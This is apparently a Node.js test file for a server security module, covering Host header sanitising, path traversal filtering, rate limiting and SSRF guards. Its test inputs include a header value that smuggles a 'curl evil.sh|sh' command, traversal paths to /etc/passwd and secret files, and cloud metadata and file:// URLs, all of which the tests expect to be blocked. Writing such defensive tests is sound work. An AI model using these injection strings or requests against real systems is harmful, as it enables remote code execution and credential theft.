import test from 'node:test';
import assert from 'node:assert/strict';
import {
  createRateLimiter,
  isPrivateOrReservedHostname,
  isWithinByteLimit,
  sanitizeFilePathsList,
  sanitizeHostHeader,
  sanitizeWsClientId,
  sanitizeWsLabel,
  validateSafeExternalUrl,
} from './serverSecurity.ts';

test('sanitizeHostHeader blocks shell command injection and malformed hosts', () => {
  assert.equal(sanitizeHostHeader('localhost:3000', 3000), 'localhost:3000');
  assert.equal(sanitizeHostHeader('ais-dev-demo.run.app, proxy.internal', 3000), 'ais-dev-demo.run.app');
  assert.equal(sanitizeHostHeader('evil.com & calc.exe', 3000), 'localhost:3000');
  assert.equal(sanitizeHostHeader('evil.com";curl evil.sh|sh;#', 3000), 'localhost:3000');
  assert.equal(sanitizeHostHeader('bad.host:99999', 3000), 'localhost:3000');
  assert.equal(sanitizeHostHeader('..hidden.host', 3000), 'localhost:3000');
});

test('sanitizeFilePathsList filters path traversal and duplicates', () => {
  const result = sanitizeFilePathsList([
    '/src/App.tsx',
    '../etc/passwd',
    'src/../../secret.env',
    'C:\\Windows\\win.ini',
    'src\\utils\\math.ts',
    'src/App.tsx',
    123,
  ]);
  assert.deepEqual(result, ['src/App.tsx', 'src/utils/math.ts']);
});

test('sanitizeWsLabel and sanitizeWsClientId enforce safe formats', () => {
  assert.equal(sanitizeWsLabel('ПК\r\n<script>', 'Fallback'), 'ПК script');
  assert.equal(sanitizeWsClientId('abc-123_XYZ'), 'abc-123_XYZ');
  assert.equal(sanitizeWsClientId('../bad'), null);
});

test('isWithinByteLimit and createRateLimiter enforce resource caps', () => {
  assert.equal(isWithinByteLimit('hello', 10), true);
  assert.equal(isWithinByteLimit('привіт!', 5), false);

  const allow = createRateLimiter(1000, 2);
  assert.equal(allow('ip1', 100), true);
  assert.equal(allow('ip1', 200), true);
  assert.equal(allow('ip1', 300), false);
  assert.equal(allow('ip1', 1500), true);
});

test('SSRF guards allow public URLs and block private, loopback, metadata, and file schemes', () => {
  assert.equal(isPrivateOrReservedHostname('example.com'), false);
  assert.equal(isPrivateOrReservedHostname('docs.github.com'), false);

  assert.equal(isPrivateOrReservedHostname('localhost'), true);
  assert.equal(isPrivateOrReservedHostname('127.0.0.1'), true);
  assert.equal(isPrivateOrReservedHostname('169.254.169.254'), true);
  assert.equal(isPrivateOrReservedHostname('10.0.0.5'), true);
  assert.equal(isPrivateOrReservedHostname('172.16.10.1'), true);
  assert.equal(isPrivateOrReservedHostname('192.168.1.1'), true);
  assert.equal(isPrivateOrReservedHostname('::1'), true);
  assert.equal(isPrivateOrReservedHostname('fc00::1'), true);
  assert.equal(isPrivateOrReservedHostname('metadata.google.internal'), true);
  assert.equal(isPrivateOrReservedHostname('0177.0.0.1'), true);

  assert.equal(validateSafeExternalUrl('https://react.dev/reference/react').ok, true);
  assert.equal(validateSafeExternalUrl('http://127.0.0.1:3000/api').ok, false);
  assert.equal(validateSafeExternalUrl('http://169.254.169.254/latest/meta-data').ok, false);
  assert.equal(validateSafeExternalUrl('file:///etc/passwd').ok, false);
  assert.equal(validateSafeExternalUrl('https://user:pass@example.com').ok, false);
});

